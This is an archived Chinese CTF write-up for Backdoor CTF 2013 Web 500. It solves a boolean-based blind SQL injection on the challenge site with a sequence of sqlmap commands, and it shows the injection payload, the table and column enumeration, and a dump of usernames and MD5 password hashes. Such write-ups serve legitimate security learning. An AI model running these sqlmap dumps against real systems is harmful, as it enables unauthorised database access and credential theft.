---
title: Backdoor CTF 2013 Web 500
author: hackfun
blog_name: Hackfun
blog_url: https://hackfun.org/
source_url: https://hackfun.org/2016/08/13/Backdoor-CTF-2013-Web-500
published_at: '2016-08-13'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- backdoor ctf 2013
- ctf
- web
- data
- sqlmap
- 布尔型盲注
summary: '#0X00-题目0X00 题目 有人提醒了H4x0r他的Web150新闻网站存在漏洞，所以H4x0r加固了网站。你现在需要找到网站 [http://hack.bckdr.in/2013-WEB-500/web500.php]管理用户的密码散列从而得到flag。'
license: 版权归原作者所有
content_hash: sha256:cfd26f6457e5b0a5144e700502be3b8ecfd7aa61af31ea1747a0c29ce8aef5f8
---

> **原文标题**：Backdoor CTF 2013 Web 500
> **作者 / 博客**：hackfun（[Hackfun](https://hackfun.org/)）
> **原文链接**：<https://hackfun.org/2016/08/13/Backdoor-CTF-2013-Web-500>
> **发布日期**：2016-08-13 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 题目

> 有人提醒了H4x0r他的Web150新闻网站存在漏洞，所以H4x0r加固了网站。你现在需要找到[网站](http://hack.bckdr.in/2013-WEB-500/web500.php)管理用户的密码散列从而得到flag。

## 0x01 解题

这题和Web 150类似，只不过这题是基于布尔型的盲注，直接上sqlmap神器:

```shell
python sqlmap.py -u http://hack.bckdr.in/2013-WEB-500/submit.php --data id=1 -p id --threads 10
```

返回结果:

```shell
---Parameter: id (POST)    Type: boolean-based blind    Title: AND boolean-based blind - WHERE or HAVING clause    Payload: id=1' AND 3770=3770 AND 'wNSD'='wNSD---...web server operating system: Linux Ubuntuweb application technology: Apache 2.4.7, PHP 5.5.9back-end DBMS: SQLite
```

获取表段：

```shell
python sqlmap.py -u http://hack.bckdr.in/2013-WEB-500/submit.php --data id=1 -p id --dbms=SQLite --technique B  --threads 10 --tables...Database: SQLite_masterdb[2 tables]+-------+| data  || users |+-------+
```

获取users表内容:

```shell
python sqlmap.py -u http://hack.bckdr.in/2013-WEB-500/submit.php --data id=1 -p id --dbms=SQLite --technique B  --threads 10 -T users --columns...Database: SQLite_masterdbTable: users[3 columns]+----------+---------+| Column   | Type    |+----------+---------+| id       | INTEGER || name     | TEXT    || password | TEXT    |+----------+---------+
```

获取name，password字段内容，得到flag:

```shell
python sqlmap.py -u http://hack.bckdr.in/2013-WEB-500/submit.php --data id=1 -p id --dbms=SQLite --technique B  --threads 10 -T users -C name,password --dump...Database: SQLite_masterdbTable: users[2 entries]+----+-------+-----------------------------------------------+| id | name  | password                                      |+----+-------+-----------------------------------------------+| 1  | john  | 1f3870be274f6c49b3e31a0c6728957f (apple)      || 2  | admin | 1d5920f4b44b27a802bd77c4f0536f5a (google.com) |+----+-------+-----------------------------------------------+
```
